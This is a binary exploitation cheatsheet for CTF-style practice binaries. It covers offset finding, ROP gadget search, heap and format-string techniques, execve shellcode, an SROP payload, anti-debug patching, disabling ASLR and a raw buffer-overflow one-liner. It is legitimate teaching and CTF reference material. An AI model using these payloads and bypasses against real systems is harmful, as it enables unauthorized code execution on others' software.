# Binary Exploitation Cheatsheet

> Quick reference for common techniques, tools, and one-liners.

---

## 0. Reconnaissance

```bash
file ./vuln                          # File type, arch, stripped?
checksec --file=./vuln               # Security mitigations
strings ./vuln | grep -E 'flag|win|shell|sh'
objdump -d ./vuln | grep -A5 'win\|system'
readelf -s ./vuln                    # Symbol table
ldd ./vuln                           # Linked libraries
nm ./vuln                            # All symbols
```

---

## 1. Finding Offset (Buffer Overflow)

```python
# pwntools cyclic
from pwn import *
pattern = cyclic(200)                   # Generate
offset  = cyclic_find(0x6161616b)       # Find from EIP/RIP crash value
offset  = cyclic_find(b'kaaa')          # From bytes

# gdb-peda
# (gdb) pattern create 200
# (gdb) r <<< pattern
# (gdb) pattern offset $rip

# Manual: buf_size + 8 (saved RBP) = offset to RIP  [x86-64]
```

---

## 2. Finding Gadgets

```bash
# ROPgadget
ROPgadget --binary ./vuln
ROPgadget --binary ./vuln --rop
ROPgadget --binary ./vuln | grep "pop rdi"
ROPgadget --binary ./libc.so.6 | grep "ret"

# Ropper
ropper --file ./vuln
ropper --file ./vuln --search "pop rdi"

# Pwntools
rop = ROP(elf)
rop.find_gadget(['pop rdi', 'ret'])

# Radare2
r2 -qc '/R pop rdi' ./vuln
```

---

## 3. Libc Version & one_gadget

```bash
# Find libc base after leak
libc_base = leak - libc.sym['puts']

# one_gadget: magic gadgets that call execve directly
one_gadget /lib/x86_64-linux-gnu/libc.so.6

# libc-database (identify by leaked address)
./identify 0x7f...put_leaked_addr
./dump puts system str_bin_sh  libc_version
```

---

## 4. Heap Exploitation Quick Reference

| Technique | Glibc | Description |
|-----------|-------|-------------|
| Tcache Poisoning | 2.27–2.31 | Overwrite fd → malloc returns arbitrary address |
| Tcache Dup | 2.27–2.31 | Double-free tcache → allocate twice |
| Fastbin Dup | Any | Double-free fastbin → dup alloc |
| Unsafe Unlink | Old | Corrupt prev/next → arbitrary write |
| House of Force | Old | Overwrite top chunk size → malloc anywhere |
| Tcache Stashing | 2.32+ | Abuse calloc to bypass safe-linking |

### Common Heap Offsets (libc 2.31 x64)
```
__malloc_hook   = libc.sym['__malloc_hook']
__free_hook     = libc.sym['__free_hook']
__realloc_hook  = libc.sym['__realloc_hook']
system          = libc.sym['system']
# Write system() to __free_hook → free(ptr_to_binsh) → shell
```

---

## 5. Format String Quick Reference

```python
# Read N-th argument (8-byte pointer)
%N$p      → print as hex
%N$x      → print as hex (32-bit)
%N$s      → print as string (dereference)

# Write value to address (pwntools)
from pwn import fmtstr_payload
payload = fmtstr_payload(offset, {target_addr: value})

# Manual %n write (slow but educational)
# To write 0x41: print 65 chars, then %N$n
```

---

## 6. Shellcode Reference

```python
from pwn import *
context.arch = 'amd64'

# Auto-generate
sc = asm(shellcraft.sh())
sc = asm(shellcraft.linux.sh())

# Manual x64 execve
sc = asm("""
    xor rdx, rdx
    xor rsi, rsi
    lea rdi, [rip+sh]
    push 59
    pop rax
    syscall
sh: .string "/bin/sh"
""")

# Check for bad bytes
assert b'\x00' not in sc    # null-free check
assert b'\x0a' not in sc    # newline-free check
```

---

## 7. SROP (Sigreturn-Oriented Programming)

```python
# Use when: you control rax and have a syscall gadget
# Sigreturn syscall = 15 (0xf)
frame = SigreturnFrame()
frame.rax = constants.SYS_execve
frame.rdi = ptr_to_binsh
frame.rsi = 0
frame.rdx = 0
frame.rip = syscall_addr

payload = b'A' * offset + p64(syscall_addr) + bytes(frame)
```

---

## 8. Anti-debug Bypass

```c
/* ptrace self-check — common anti-debug */
if (ptrace(PTRACE_TRACEME, 0, 1, 0) < 0) { exit(1); }

/* Bypass via GDB patch or LD_PRELOAD wrapper */
```

```bash
# Patch the ptrace call to always return 0
r2 -w -c 'wa xor eax,eax; ret @ sym.ptrace' ./vuln
# Or nop the check entirely
```

---

## 9. Useful Environment Variables

```bash
LD_PRELOAD=./custom_libc.so ./vuln     # Override libc
LD_LIBRARY_PATH=./libs ./vuln          # Add library path
GLIBC_TUNABLES=glibc.malloc.check=0   # Disable heap checks

# Disable ASLR for testing
echo 0 | sudo tee /proc/sys/kernel/randomize_va_space
```

---

## 10. CTF One-liners

```bash
# Dump all ROP gadgets from binary + libc
ROPgadget --binary ./vuln --binary /lib/x86_64-linux-gnu/libc.so.6 > gadgets.txt

# Find offset where canary lives (GDB)
# (gdb) x/40gx $rsp → look for value ending in 00

# Quick win check
r2 -qc 'aaa; pdf @ sym.win' ./vuln 2>/dev/null | head -5

# Print GOT table
objdump -R ./vuln

# One-liner pwn (no pwntools)
python3 -c "import sys; sys.stdout.buffer.write(b'A'*72 + b'\xf0\x05\x40\x00\x00\x00\x00\x00')" | ./vuln
```

---

## 11. Mitigations Summary

| Mitigation | Effect | Common Bypass |
|------------|--------|---------------|
| Stack Canary | Detects stack overflow | Leak canary via fmt string / info disclosure |
| NX / DEP | Stack not executable | ROP / ret2libc / shellcraft in RWX region |
| ASLR | Randomizes memory layout | Leak pointer → compute base |
| PIE | Randomizes binary base | Leak code pointer |
| Full RELRO | GOT read-only | Use libc hooks (__free_hook, __malloc_hook) |
| SafeStack | Separates safe/unsafe stacks | Heap exploitation instead |
